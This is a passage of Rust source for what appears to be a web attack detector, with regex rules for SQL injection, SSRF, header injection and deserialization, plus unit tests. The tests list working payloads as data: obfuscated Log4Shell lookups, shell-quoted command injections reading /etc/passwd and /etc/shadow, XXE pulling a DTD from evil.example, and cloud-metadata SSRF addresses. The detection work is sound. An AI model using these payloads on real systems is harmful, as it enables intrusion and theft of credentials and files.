            (("ssrf_scheme", SSRF, 7.0), &["url:", "jar:file"], r"(?i)^\s*(?:url:(?:file|https?|ftp|jar)|jar:file):"),
            (("ssrf_internal_address", SSRF, 5.0), &["://[f"], r"(?i)^\s*https?://\[(?:fe[89ab][0-9a-f]|f[cd][0-9a-f]{2}):[0-9a-f:.]*(?:%[\w.-]+)?\](?::\d+)?(?:[/?#]\S*)?\s*$"),
            (("ldap_password_match", LDAP, 7.0), &["userpassword:"], r"(?i)\buserpassword:\d+(?:\.\d+)+:="),
            (("system_path", FILES, 7.0), &["proc/"], r"(?i)^\s*/proc/(?:interrupts|loadavg|modules|partitions|filesystems|kallsyms|iomem|ioports|stat|swaps|uptime|devices)\s*$"),
            // a line break that only appears once the characters are cut down to one byte
            (("encoded_header", "HTTP Response Splitting", 8.0), &["嘍", "嘊"], r"(?i)(?:嘍|嘊)\s*(?:set-cookie|location|content-type|refresh)\s*:"),
            // -- more SQL
            // Oracle's packages that reach other machines, and a delay whatever its argument
            (("sql_server_access", SQL, 8.0), &["utl_", "httpuritype", "pg_sleep", "dbms_ldap"], r"(?i)\b(?:utl_http|utl_inaddr|utl_smtp|utl_tcp|dbms_ldap)\s*\.\s*\w|\bhttpuritype\s*\(|\bpg_sleep(?:_for|_until)?\s*\(\s*[\w'\[]"),
            // a thing compared with itself, where a query chooses what to answer
            (("sql_tautology", SQL, 6.0), &["when", "if(", "if (", "make_set", "elt(", "between"], r"(?i)\bcase\s+when\s*\(?\s*([\w\[\]]{1,24})\s*=\s*\1[\s)]|\b(?:iif|if|make_set|elt)\s*\(\s*([\w\[\]]{1,24})\s*=\s*\2\s*[,)]|^\s*['\x22)]*\s*or\s+\d+\s+between\s+\d+\s+and\s+\d+\s*(?:--.*|#.*)?$"),
            (("sql_quote_disguised", SQL, 6.0), &["’", "‘"], r"(?i)(?:’|‘)\s*(?:or|and)\s*(?:’|‘)?\w{1,20}(?:’|‘)?\s*="),
            (("sql_variable_assignment", SQL, 7.0), &["set @"], r"(?i);\s*set\s+@\w{1,40}\s*=\s*(?:b'[01]|0x[0-9a-f]|concat\b|\(?\s*select\b)"),
        ];
        let mut literals: Vec<&str> = Vec::new();
        let mut calls_for: Vec<u64> = Vec::new();
        for (index, (_, needed, _)) in table.iter().enumerate() {
            for literal in *needed {
                let at = literals.iter().position(|known| known == literal).unwrap_or_else(|| {
                    literals.push(literal);
                    calls_for.push(0);
                    literals.len() - 1
                });
                calls_for[at] |= 1 << index;
            }
        }
        Table {
            constructs: table.iter().map(|(construct, _, pattern)| (*construct, Single::new(pattern).expect("built-in expression compiles"))).collect(),
            literals: aho_corasick::AhoCorasick::builder().ascii_case_insensitive(true).kind(Some(aho_corasick::AhoCorasickKind::DFA)).build(&literals).expect("built-in literals compile"),
            calls_for,
        }
    });
    // most values hold none of them, and saying so is the quicker search
    if !TABLE.literals.is_match(value) {
        return None;
    }
    let mut wanted = 0u64;
    for found in TABLE.literals.find_overlapping_iter(value) {
        wanted |= TABLE.calls_for[found.pattern().as_usize()];
    }
    if wanted == 0 {
        return None;
    }
    let value = &*short_spaces(value);
    TABLE.constructs.iter().enumerate().find(|(index, (_, re))| wanted & 1 << index != 0 && re.has_match(value)).map(|(_, (construct, _))| *construct)
}

/// What `construct` finds, and what it finds in a command once the shell's
/// quoting is taken away: `w"h"o'am'i`, `who\ami` and `cat${IFS}/etc/passwd`
/// all run the command they spell.
pub fn construct_or_command(value: &[u8]) -> Option<Construct> {
    construct(value).or_else(|| {
        let plain = shell_words(value)?;
        construct(&plain).filter(|(name, _, _)| matches!(*name, "os_command_chain" | "reverse_shell"))
    })
}

fn shell_words(value: &[u8]) -> Option<Vec<u8>> {
    if !value.iter().any(|c| matches!(c, b'\'' | b'"' | b'\\' | b'$')) {
        return None;
    }
    let mut plain = Vec::with_capacity(value.len());
    let mut at = 0;
    while at < value.len() {
        let rest = &value[at..];
        if let Some(skip) = [&b"${IFS}"[..], b"$IFS"].iter().find(|s| rest.starts_with(s)).map(|s| s.len()) {
            plain.push(b' ');
            at += skip;
            continue;
        }
        if rest.starts_with(b"$@") || rest.starts_with(b"$'") {
            at += 1 + usize::from(rest[1] == b'@');
            continue;
        }
        if !matches!(value[at], b'\'' | b'"' | b'\\') {
            plain.push(value[at]);
        }
        at += 1;
    }
    (plain != value).then_some(plain)
}

/// Reported by the deep parser in place of a PHP object it is about to take
/// apart into fields: what says it is an object is gone once it has.
pub const SERIALIZED_OBJECT_MARKER: &[u8] = b"5d1f0c1e-serialized-object-a7c2";

/// Whether a value begins as a PHP object written out by `serialize` does:
/// `O:8:"stdClass":...`. Arrays and scalars are data; an object names a class
/// for `unserialize` to make, which is the attack.
pub fn php_object(value: &[u8]) -> bool {
    let value = value.trim_ascii_start();
    let digits = value.get(2..).map_or(0, |rest| rest.iter().take_while(|c| c.is_ascii_digit()).count());
    matches!(value, [b'O' | b'C', b':', ..]) && (1..=5).contains(&digits) && value[2 + digits..].starts_with(b":\"")
}

/// Whether decoded bytes are an object written out for a deserializer: the
/// streams of Java, .NET and Python begin with the same bytes every time.
pub fn serialized_stream(bytes: &[u8]) -> bool {
    bytes.starts_with(&[0xac, 0xed, 0x00, 0x05])
        || bytes.starts_with(&[0x00, 0x01, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff])
        // a pickle: its protocol, and the full stop every one ends with
        || matches!(bytes, [0x80, 2..=5, .., b'.']) && bytes.len() >= 8
}

/// How much of an address in a path is looked at. A path made of thousands of
/// them would otherwise be read to its end once for each.
const ADDRESS_LENGTH: usize = 1024;

/// The places in a path where an address begins: `/fetch/http://10.0.0.1/`.
/// What `construct` looks for at the start of a value begins there.
pub fn addresses_in_path(path: &[u8]) -> impl Iterator<Item = &[u8]> {
    let scheme = |c: &u8| c.is_ascii_alphanumeric() || matches!(c, b'.' | b'+' | b'-');
    path.windows(3).enumerate().filter(|(_, w)| w == b"://").filter_map(move |(at, _)| {
        let start = at - path[..at].iter().rev().take_while(|c| scheme(c)).count();
        (start < at && start > 0).then(|| &path[start..path.len().min(start + ADDRESS_LENGTH)])
    })
}

/// A header added to the response through a value: a line break, then a
/// header's name. Looked for where a value can end up in a response's head:
/// the address, a cookie, a header.
pub fn header_injection(value: &[u8]) -> bool {
    static HEADER: LazyLock<Single> =
        LazyLock::new(|| Single::new(r"(?i)[\r\n]\s*(?:set-cookie|location|content-(?:type|length|disposition)|refresh|x-[\w-]{1,40})\s*:").expect("built-in expression compiles"));
    value.iter().any(|c| matches!(c, b'\r' | b'\n')) && HEADER.has_match(&short_spaces(value))
}

/// What a name says when the name is the attack: of a parameter, a form
/// field, a JSON key with the keys above it (`user.$ne`, `a[__proto__][x]`).
pub fn name_construct(name: &str) -> Option<Construct> {
    if !name.bytes().any(|c| matches!(c, b'$' | b'_' | b'.' | b'[')) {
        return None;
    }
    let mut parts = name.split(['.', '[', ']']).filter(|part| !part.is_empty()).map(|part| part.trim_matches(['\'', '"']));
    let mut found: Option<Construct> = None;
    let mut keep = |construct: Construct| {
        if found.is_none_or(|f| f.2 < construct.2) {
            found = Some(construct);
        }
    };
    let root = parts.clone().next().unwrap_or("").to_ascii_lowercase();
    let mut before = "";
    for part in &mut parts {
        match part {
            // every object's prototype, reached through a key
            "__proto__" => keep(("prototype_key", "Prototype Pollution", 8.0)),
            "prototype" if before == "constructor" => keep(("prototype_key", "Prototype Pollution", 8.0)),
            "classLoader" if before == "module" => keep(("class_loader", "Remote Code Execution", 9.0)),
            // MongoDB runs these as JavaScript
            "$where" | "$function" | "$accumulator" => keep(("nosql_code", "NoSQL Injection", 9.0)),
            // A query operator where a value was expected: `password[$ne]=x`
            // matches every password. Applications that take whole queries
            // from their clients name the place for it. (`$type` is not among
            // them: serializers name an object's class with that key.)
            "$ne" | "$gt" | "$gte" | "$lt" | "$lte" | "$regex" | "$nin" | "$in" | "$exists" | "$not" | "$or" | "$and" | "$nor" | "$expr" | "$eq" | "$elemMatch" | "$options"
                if !matches!(root.as_str(), "filter" | "filters" | "where" | "query" | "q" | "find" | "search" | "selector" | "criteria" | "conditions" | "match") =>
            {
                keep(("nosql_operator", "NoSQL Injection", 5.0))
            }
            _ => {}
        }
        before = part;
    }
    found
}

/// Cookies that scripts of analytics and advertising services set and read in
/// the browser. The site's own code never reads them, so what they hold reaches
/// nothing an attack could use, and their random-looking content is a common
/// false alarm. Names ending in `*` stand for a family of cookies.
const CLIENT_SIDE_COOKIES: &[&str] = &[
    // Sourcebuster (WooCommerce order attribution)
    "sbjs_*",
    // Adobe Analytics and Experience Cloud
    "s_sq", "s_pers", "s_sess", "s_cc", "s_ppv", "s_ppvl", "s_nr", "s_vnum", "s_invisit", "AMCV_*", "AMCVS_*", "mbox",
    // Meta, Google Ads, Microsoft Ads, Pinterest, TikTok, Snap
    "_fbp", "_fbc", "_gcl_*", "_uetsid", "_uetvid", "_pin_unauth", "_ttp", "_scid",
    // Hotjar, Microsoft Clarity, Contentsquare, Matomo
    "_hj*", "_clck", "_clsk", "_cs_*", "_pk_*",
    // Xandr (AppNexus), Quantcast, Yandex Metrica's browser hints
    "anj", "uuid2", "__qca", "bh",
    // Dynatrace real-user monitoring
    "dtSa", "dtCookie", "dtPC", "rxVisitor", "rxvt", "dtLatC",
    // Tealium, OneTrust consent
    "utag_main", "OptanonConsent", "OptanonAlertBoxClosed",
    // Google Analytics (classic)
    "__utm*",
];

/// Whether `name` (as the deep parser reports it, `cookie.part`) belongs to a
/// cookie of `CLIENT_SIDE_COOKIES`.
pub fn client_side_cookie(name: &str) -> bool {
    let cookie = name.split('.').next().unwrap_or(name);
    CLIENT_SIDE_COOKIES.iter().any(|known| match known.strip_suffix('*') {
        Some(family) => cookie.starts_with(family),
        None => cookie == *known,
    })
}

/// Whether `param` holds what a Content Security Policy violation report
/// quotes: the address blocked, a sample of the blocked script, or the page's
/// policy. Those carry script and URL fragments by nature. Covers the classic
/// `csp-report` and the Reporting API's `csp-violation` report.
pub fn csp_report_field(param: &str, value: &[u8]) -> bool {
    static POLICY: LazyLock<Single> =
        LazyLock::new(|| Single::new(r"(?i)default-src\s+[^\w]+.*report-(?:uri|to)\s+[^\w]+").expect("built-in expression compiles"));
    match param {
        "csp-report.blocked-uri" | "csp-report.script-sample" | "body.blockedURL" | "body.sample" => true,
        "csp-report.original-policy" | "body.originalPolicy" => POLICY.has_sure_match(value),
        _ => false,
    }
}

/// Whether `value` is a Content Security Policy and nothing else: directives
/// the standard names, each followed by quoted keywords, schemes and host
/// sources. A policy quoted in a violation report holds script and URL
/// fragments the scan scores high, but nothing outside that grammar fits in.
pub fn csp_policy(value: &[u8]) -> bool {
    const DIRECTIVES: &[&str] = &[
        "default-src", "script-src", "script-src-elem", "script-src-attr", "style-src", "style-src-elem", "style-src-attr",
        "img-src", "font-src", "connect-src", "media-src", "object-src", "frame-src", "child-src", "worker-src",
        "manifest-src", "prefetch-src", "fenced-frame-src", "base-uri", "form-action", "frame-ancestors", "navigate-to",
        "report-uri", "report-to", "sandbox", "upgrade-insecure-requests", "block-all-mixed-content",
        "require-trusted-types-for", "trusted-types", "plugin-types", "referrer", "require-sri-for", "webrtc",
    ];
    // quoted keywords and hashes ('self', 'nonce-...'; a `+` in a nonce may
    // come decoded as a space), or a scheme, host or path source
    const SOURCE: &str = r"(?:'[a-z0-9+/=_ .-]*'|[a-z0-9*/][a-z0-9.*:/_%?=&~+@!,$#-]*)";
    static SOURCES: LazyLock<Single> = LazyLock::new(|| {
        Single::new(&format!(r"(?i)^\s*(?:{SOURCE}(?:\s+{SOURCE})*)?\s*$")).expect("built-in expression compiles")
    });
    let Ok(text) = std::str::from_utf8(value) else {
        return false;
    };
    let mut directives = 0;
    for directive in text.split(';').map(str::trim).filter(|d| !d.is_empty()) {
        let (name, sources) = directive.split_once(char::is_whitespace).unwrap_or((directive, ""));
        if !DIRECTIVES.iter().any(|known| known.eq_ignore_ascii_case(name)) || !SOURCES.has_sure_match(sources.as_bytes()) {
            return false;
        }
        directives += 1;
    }
    directives > 0
}

/// Whether a request path asks for a static file, with nothing that could
/// climb out of the folder it names. A path like `/etc/clientlibs/site.css`
/// (Adobe Experience Manager keeps its files there) is no probe for `/etc`.
pub fn static_asset_path(path: &[u8]) -> bool {
    const EXTENSIONS: &[&str] = &["js", "mjs", "css", "map", "png", "jpg", "jpeg", "gif", "webp", "avif", "svg", "ico", "woff", "woff2", "ttf", "otf", "eot", "mp4", "webm"];
    if path.windows(2).any(|w| w == b"..") || path.iter().any(|c| matches!(c, b'%' | b'\\' | 0 | b';')) {
        return false;
    }
    let file = path.rsplit(|c| *c == b'/').next().unwrap_or(path);
    let Some(dot) = file.iter().rposition(|c| *c == b'.') else {
        return false;
    };
    let extension = &file[dot + 1..];
    EXTENSIONS.iter().any(|known| known.as_bytes().eq_ignore_ascii_case(extension))
}

/// The parts of a value written in a format whose punctuation is no attack:
/// each part is judged on its own instead of the whole. An attack inside a part
/// is still found; an attack that breaks the format leaves the value whole.
///
/// - beacons of Dynatrace real-user monitoring: `$a=...$rid=...$tvn=/`
/// - XPath paths of page elements, as click tracking reports them:
///   `//*[@id='nav-signin']/a/span`; the parts are the quoted names
/// - Python literals of lists and dictionaries: `{'genders':['a','b']}`
pub fn parts(value: &[u8]) -> Option<Vec<Vec<u8>>> {
    dynatrace_beacon(value).or_else(|| element_path(value)).or_else(|| python_literal(value))
}

fn dynatrace_beacon(value: &[u8]) -> Option<Vec<Vec<u8>>> {
    static PAIR: LazyLock<Single> = LazyLock::new(|| Single::new(r"^[a-zA-Z][a-zA-Z0-9]{0,15}=").expect("built-in expression compiles"));
    let rest = value.strip_prefix(b"$")?;
    let mut parts = Vec::new();
    for pair in rest.split(|c| *c == b'$') {
        if !PAIR.has_sure_match(pair) {
            return None;
        }
        let at = pair.iter().position(|c| *c == b'=')?;
        parts.push(pair[at + 1..].to_vec());
    }
    (parts.len() >= 2).then_some(parts)
}

fn element_path(value: &[u8]) -> Option<Vec<Vec<u8>>> {
    // steps are elements of a page, so a path of files never fits
    const ELEMENTS: &str = "a|abbr|article|aside|b|body|button|canvas|dd|details|div|dl|dt|em|fieldset|figure|footer|form|g|h[1-6]|header|html|i|img|input|label|li|main|nav|ol|option|p|path|picture|section|select|small|source|span|strong|summary|svg|table|tbody|td|textarea|th|thead|tr|u|ul|use|video";
    static PATH: LazyLock<Single> = LazyLock::new(|| {
        let step = format!(r#"/{{1,2}}(?:\*|(?:{ELEMENTS}))(?:\[(?:\d+|@[\w-]+=(?:'[^'"\[\]]*'|"[^'"\[\]]*"))\])?"#);
        Single::new(&format!(r"(?i)^(?:{step})+$")).expect("built-in expression compiles")
    });
    if !value.starts_with(b"//") || !PATH.has_sure_match(value) {
        return None;
    }
    let quoted: Vec<Vec<u8>> = value.split(|c| *c == b'\'' || *c == b'"').skip(1).step_by(2).map(<[u8]>::to_vec).collect();
    Some(quoted)
}

fn python_literal(value: &[u8]) -> Option<Vec<Vec<u8>>> {
    if !(value.starts_with(b"{'") || value.starts_with(b"['")) || value.contains(&b'"') || value.contains(&b'\\') {
        return None;
    }
    let json: Vec<u8> = value.iter().map(|c| if *c == b'\'' { b'"' } else { *c }).collect();
    let parsed: serde_json::Value = serde_json::from_slice(&json).ok()?;
    let mut parts = Vec::new();
    fn leaves(v: &serde_json::Value, out: &mut Vec<Vec<u8>>) {
        match v {
            serde_json::Value::String(s) => out.push(s.as_bytes().to_vec()),
            serde_json::Value::Array(items) => items.iter().for_each(|i| leaves(i, out)),
            serde_json::Value::Object(map) => map.iter().for_each(|(k, v)| {
                out.push(k.as_bytes().to_vec());
                leaves(v, out);
            }),
            _ => {}
        }
    }
    leaves(&parsed, &mut parts);
    Some(parts)
}

/// Whether a request path names nothing but a system folder: `/var`, `/etc/`.
/// Probes for those folders ask for what is inside them.
pub fn bare_system_folder(path: &[u8]) -> bool {
    const FOLDERS: &[&str] = &["/var", "/etc", "/tmp", "/usr", "/bin", "/opt", "/home", "/proc", "/log", "/logs"];
    let path = path.strip_suffix(b"/").unwrap_or(path);
    FOLDERS.iter().any(|folder| folder.as_bytes().eq_ignore_ascii_case(path))
}

/// Whether an XML document declares entities, or takes its DTD from an
/// address other than the W3C's. Either lets the parser fetch files or
/// addresses (`<!ENTITY x SYSTEM "file:///etc/passwd">`, an external DTD with
/// more of them) or expand without end (the billion laughs). The parser the
/// original uses reports only external entities whose address it can parse.
pub fn xml_declarations(markup: &[u8]) -> bool {
    static DECLARES: LazyLock<Single> = LazyLock::new(|| {
        Single::new(r#"(?i)<!ENTITY\s|<!DOCTYPE\s+[^\s\[>]+\s+(?:SYSTEM\s+|PUBLIC\s+(?:"[^"]*"|'[^']*')\s+)(?!["']https?://www\.w3\.org/)["']"#)
            .expect("built-in expression compiles")
    });
    markup.windows(2).any(|w| w == b"<!") && DECLARES.has_match(markup)
}

/// Whether markup carries script: an event handler attribute, a `javascript:`
/// address or a script element. Read as XML, such markup is split into its
/// attribute values and loses what makes it an attack, so it is judged whole as
/// well, as markup with a known HTML tag already is.
pub fn markup_with_script(markup: &[u8]) -> bool {
    static SCRIPT: LazyLock<Single> = LazyLock::new(|| {
        Single::new(r#"(?i)[\s/"']on[a-z]{3,}\s*=|javascript\s*:|<script[\s>/]"#).expect("built-in expression compiles")
    });
    SCRIPT.has_match(markup)
}

/// Whether a value looks like a random token: long, made only of the
/// characters of base64 and its URL-safe form, with letters of both cases and
/// digits mixed as chance mixes them. Text, and attacks, are made of words.
pub fn random_token(value: &[u8]) -> bool {
    if value.len() < 32 || !value.iter().all(|c| c.is_ascii_alphanumeric() || matches!(c, b'+' | b'/' | b'=' | b'_' | b'-' | b'.' | b':')) {
        return false;
    }
    let class = |c: u8| match c {
        b'a'..=b'z' => 1,
        b'A'..=b'Z' => 2,
        b'0'..=b'9' => 3,
        _ => 0,
    };
    let mut counts = [0usize; 4];
    value.iter().for_each(|c| counts[class(*c)] += 1);
    let changes = value.windows(2).filter(|w| class(w[0]) != class(w[1])).count();
    // base64 of random bytes: a quarter of digits and each case, a change of
    // kind at more than half the characters
    counts[1] * 8 >= value.len() && counts[2] * 8 >= value.len() && counts[3] * 16 >= value.len() && changes * 10 >= value.len() * 4
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn log4j_lookups_are_resolved() {
        for payload in [
            "${jndi:ldap://x/a}",
            "${${lower:j}ndi:${lower:l}${lower:d}a${lower:p}://x/z}",
            "${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://x/poc}",
            "${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap${env:BARFOO:-:}//x/a}",
            "${j${${:-l}${:-o}${:-w}${:-e}${:-r}:n}di:ldap://x/z}",
            "${jnd${sys:SYS_NAME:-i}:ldap://x/z}",
            "${j${k8s:k5:-ND}i${sd:k5:-:}ldap://x:1389/o}",
            "${${what:ever:-j}${some:thing:-n}${other:thing:-d}${and:last:-i}:ldap://x/z}",
            "${${::-j}ndi:dns://${env:USERNAME}.x}",
        ] {
            assert!(log4shell(payload.as_bytes()), "{payload}");
        }
        for ordinary in ["price ${amount}", "${user.name} wrote", "${a:-b}", "$5 {not a lookup}", "jndi is a Java API", "{\"a\":\"${x}\"}"] {
            assert!(!log4shell(ordinary.as_bytes()), "{ordinary}");
        }
        // a lookup nested without end does not loop
        assert!(!log4shell("${${${${${${${${".as_bytes()));
    }

    #[test]
    fn client_side_cookies() {
        for name in ["sbjs_current_add", "s_sq", "s_sq.oid", "AMCV_1234%40AdobeOrg", "_hjSessionUser_123", "anj", "__utma", "_pk_id.1.abcd"] {
            assert!(client_side_cookie(name), "{name}");
        }
        for name in ["session", "s_sql", "anjali", "sbjs", "mage-messages", "checkout_session_token__cn__x", "PHPSESSID"] {
            assert!(!client_side_cookie(name), "{name}");
        }
    }

    #[test]
    fn csp_reports() {
        assert!(csp_report_field("csp-report.blocked-uri", b"javascript:alert(1)"));
        assert!(csp_report_field("csp-report.original-policy", b"default-src 'self'; script-src 'self'; report-uri /csp"));
        assert!(!csp_report_field("csp-report.original-policy", b"<script>alert(1)</script>"));
        assert!(!csp_report_field("comment", b"default-src 'self'; report-uri /csp"));
    }

    #[test]
    fn csp_policies() {
        for policy in [
            "default-src 'self'; script-src 'self' 'unsafe-inline' https://cdn.example.com; report-uri /csp",
            "script-src https: 'strict-dynamic' 'report-sample' 'nonce-6zyswb0 ic2fqtcz311s7oz8q6qqc7jpmprvzpodqqw='; base-uri 'self';report-to csp-endpoint",
            "upgrade-insecure-requests; frame-ancestors 'self'; img-src data: https://*.example.com/images/ blob:",
        ] {
            assert!(csp_policy(policy.as_bytes()), "{policy}");
        }
        for other in [
            "default-src 'self'; <script>alert(1)</script>",
            "script-src javascript:alert(1)",
            "x' or '1'='1",
            "default-src 'self' 1'or'1'='1",
            "img-src x onerror=alert`1`",
            "",
            "select-src 'self'",
        ] {
            assert!(!csp_policy(other.as_bytes()), "{other}");
        }
    }

    #[test]
    fn static_assets() {
        for path in ["/etc/clientlibs/site.min.css", "/etc.clientlibs/x/y.js", "/etc/designs/icons/a.SVG"] {
            assert!(static_asset_path(path.as_bytes()), "{path}");
        }
        for path in ["/etc/passwd", "/../../etc/passwd.css", "/etc/passwd%00.js", "/etc/x;.js", "/var", "/logs/ingest", "/a/b.php"] {
            assert!(!static_asset_path(path.as_bytes()), "{path}");
        }
    }

    #[test]
    fn formats_judged_in_parts() {
        let parts_of = |v: &str| parts(v.as_bytes()).map(|p| p.into_iter().map(|p| String::from_utf8(p).unwrap()).collect::<Vec<_>>());
        assert_eq!(parts_of("$a=1%7C2%7C_event_$rId=RID_2418$tvn=/").unwrap(), ["1%7C2%7C_event_", "RID_2418", "/"]);
        assert_eq!(parts_of("//*[@id='nav-flyout']/a/span").unwrap(), ["nav-flyout"]);
        assert_eq!(parts_of("//*[@id=\"wccom-user\"]/a[1]").unwrap(), ["wccom-user"]);
        assert_eq!(parts_of("{'genders':['facet_idtwvu','facet_idv29tzw4=']}").unwrap(), ["genders", "facet_idtwvu", "facet_idv29tzw4="]);
        // what an attack inside a part looks like is kept in the part
        assert_eq!(parts_of("{'q':['1 union select password from users']}").unwrap()[1], "1 union select password from users");
        for whole in [
            "$a=1$<script>alert(1)</script>",
            "$a=1",
            "//*[@id='x' or '1'='1']",
            "//user[name/text()='' or 1=1 or ''='']",
            "{'a':'b'} or 1=1",
            "{'a':\"b\"}",
            "' or '1'='1",
            "/usr/bin/id",
            "//usr/bin/id",
            "//bin/i[@a='d']",
        ] {
            assert!(parts(whole.as_bytes()).is_none(), "{whole}");
        }
    }

    #[test]
    fn bare_folders() {
        assert!(bare_system_folder(b"/var") && bare_system_folder(b"/ETC/"));
        assert!(!bare_system_folder(b"/var/log/auth.log") && !bare_system_folder(b"/etc/passwd") && !bare_system_folder(b"/variants"));
    }

    #[test]
    fn xml_that_declares() {
        for markup in [
            "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///C:\\Windows\\win.ini\">]><r>&x;</r>",
            "<!DOCTYPE lolz [<!ENTITY lol \"lol\"><!ENTITY lol2 \"&lol;&lol;\">]><lolz>&lol2;</lolz>",
            "<!DOCTYPE data SYSTEM \"http://evil.example/x.dtd\"><data>&send;</data>",
            "<!DOCTYPE d PUBLIC \"-//X//EN\" 'http://evil.example/x.dtd'><d/>",
        ] {
            assert!(xml_declarations(markup.as_bytes()), "{markup}");
        }
        for markup in [
            "<?xml version=\"1.0\"?><order><id>7</id></order>",
            "<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\"><svg/>",
            "<!DOCTYPE html><html><body>x</body></html>",
            "<note>an ENTITY is a word</note>",
        ] {
            assert!(!xml_declarations(markup.as_bytes()), "{markup}");
        }
    }

    #[test]
    fn markup_carrying_script() {
        for markup in ["<bgsound ondrag=\"confirm(1)\">", "<a69/onclick=[1].findIndex(alert)>", "<x href='javascript:alert(1)'>", "<y><script>alert(1)</script></y>"] {
            assert!(markup_with_script(markup.as_bytes()), "{markup}");
        }
        for markup in ["<order><online>yes</online></order>", "<p>Read the description</p>", "<item name=\"one\"/>"] {
            assert!(!markup_with_script(markup.as_bytes()), "{markup}");
        }
    }

    #[test]
    fn random_tokens() {
        for token in [
            "s747x4cKcqZlo6E8q8ekVjni1BiRjposaPrOI/rd7H4fbxmHwOj9wbm4ihMZHi3/sh/KVrclxNCWFYo9k13Em1EgdflOonyxtVmsWF5",
            "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
        ] {
            assert!(random_token(token.as_bytes()), "{token}");
        }
        for text in [
            "1+uNiOn+sElEcT+password+FrOm+users--+-+aaaaaaaaaaaaaaaaaaaaa",
            "/etc/passwd/etc/passwd/etc/passwd/etc/passwd",
            "short1Ab",
            "1'+OR+'1'='1'--+-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            "${jndi:ldap://x}AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
        ] {
            assert!(!random_token(text.as_bytes()), "{text}");
        }
    }

    #[test]
    fn mysql_comments() {
        assert_eq!(unwrap_mysql_comments(b"(/*!12345sELecT*/(@)from x)").as_deref(), Some(&b"( sELecT (@)from x)"[..]));
        assert_eq!(unwrap_mysql_comments(b"a /* plain comment */ b"), None);
    }

    #[test]
    fn sql_constructs() {
        for (value, name) in [
            ("select @@version", "sql_server_variable"),
            ("pg_SLEEP(5)#", "sql_time_delay"),
            ("1 AND SLEEP(5)", "sql_time_delay"),
            ("+benchmark(3200,SHA1(1))+'", "sql_time_delay"),
            (" AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',5)", "sql_time_delay"),
            ("RANDOMBLOB(1000000000/2)", "sql_time_delay"),
            ("select current_setting('data_directory');", "sql_server_access"),
            ("select load_file(0x2f)", "sql_server_access"),
            ("1 AND SELECT SUBSTR(table_name,1,1) FROM information_schema.tables > 'A'", "sql_catalog"),
            ("select name from sysibm.syscolumns;", "sql_catalog"),
            ("admin\" --", "sql_quote_comment"),
            ("admin' #", "sql_quote_comment"),
        ] {
            assert_eq!(sql_construct(value.as_bytes()), Some(name), "{value}");
        }
        for ordinary in [
            "jane.doe@example.com",
            "I'll sleep(ish) at 10",
            "Benchmark results 2024",
            "see section 4.2 - details",
            "#hashtag and @mention",
            "He said \"hi\" -- then left",
            "information_schema is a word",
            "it's",
        ] {
            assert_eq!(sql_construct(ordinary.as_bytes()), None, "{ordinary}");
        }
    }

    #[test]
    fn statements_written_in_hex_are_read() {
        // `select @@version` in UTF-16, and `waitfor delay '0:0:5'` as bytes
        assert!(hex_statement(b"0x730065006c00650063007400200040004000760065007200730069006f006e00"));
        assert!(hex_statement(b"declare @s varchar(99) set @s=0x77616974666f722064656c61792027303a303a3527 exec(@s)"));
        for ordinary in ["0xFF00AA", "0xdeadbeefcafebabe0123456789abcdef", "color 0x1a2b3c4d5e6f7a8b9c", "sha 0x9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08", "/cr/v/c01/240620xc708b0fde394ac40403f.js"] {
            assert!(!hex_statement(ordinary.as_bytes()), "{ordinary}");
        }
    }

    #[test]
    fn commands_are_found_through_the_shells_quoting() {
        let name = |value: &str| construct_or_command(value.as_bytes()).map(|(name, _, _)| name);
        for value in ["| w\"h\"o\"a\"m\"i", "& whoa\\mi", "; $'whoami'", "x;cat${IFS}/etc/passwd", "|c'a't$IFS/etc/shadow"] {
            assert_eq!(name(value), Some("os_command_chain"), "{value}");
        }
        for ordinary in ["it's \"whoami\" in the docs", "price: $5; it's id"] {
            assert_eq!(name(ordinary), None, "{ordinary}");
        }
    }

    #[test]
    fn constructs_are_found_and_ordinary_text_is_not() {
        let name = |value: &str| construct(value.as_bytes()).map(|(name, _, _)| name);
        for (value, expected) in [
            ("http://169.254.169.254/latest/meta-data/", "ssrf_cloud_metadata"),
            ("see http://metadata.google.internal/computeMetadata/v1/ please", "ssrf_cloud_metadata"),
            ("gopher://127.0.0.1:6379/_FLUSHALL", "ssrf_scheme"),
            (" file:///etc/hostname", "ssrf_scheme"),
            ("http://2130706433/", "ssrf_obscured_host"),
            ("http://0x7f.0x0.0x0.0x1/", "ssrf_obscured_host"),
            ("http://0177.0.0.1/admin", "ssrf_obscured_host"),
            ("http://localhost:8080/admin", "ssrf_internal_address"),
            ("http://192.168.1.1/", "ssrf_internal_address"),
            ("http://[::1]/", "ssrf_internal_address"),
            ("php://filter/convert.base64-encode/resource=index.php", "stream_wrapper"),
            ("phar://uploads/a.jpg/x.php", "stream_wrapper"),
            ("..;/..;/manager/html", "path_parameter_traversal"),
            ("../../.git/config", "sensitive_file"),
            ("/app/.env", "sensitive_file"),
            ("/etc/shadow", "sensitive_file"),
            ("rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHD", "serialized_object"),
            ("AAEAAAD/////AQAAAAAAAAAMAgAAAElTeXN0ZW0=", "serialized_object"),
            (r#"a:1:{i:0;O:21:"JDatabaseDriverMysqli":0:{}}"#, "serialized_php_object"),
            (r#"!!python/object/apply:os.system ["id"]"#, "yaml_object_tag"),
            ("--- !ruby/object:Gem::Installer", "yaml_object_tag"),
            ("org.apache.commons.collections.functors.InvokerTransformer", "gadget_class"),
            ("x java.lang.Runtime y", "gadget_class"),
            ("{{''.__class__.__mro__[1].__subclasses__()}}", "template_internals"),
            ("${T(java.lang.Runtime).getRuntime().exec('id')}", "gadget_class"),
            ("{{range.constructor(\"return global.process.mainModule\")()}}", "template_internals"),
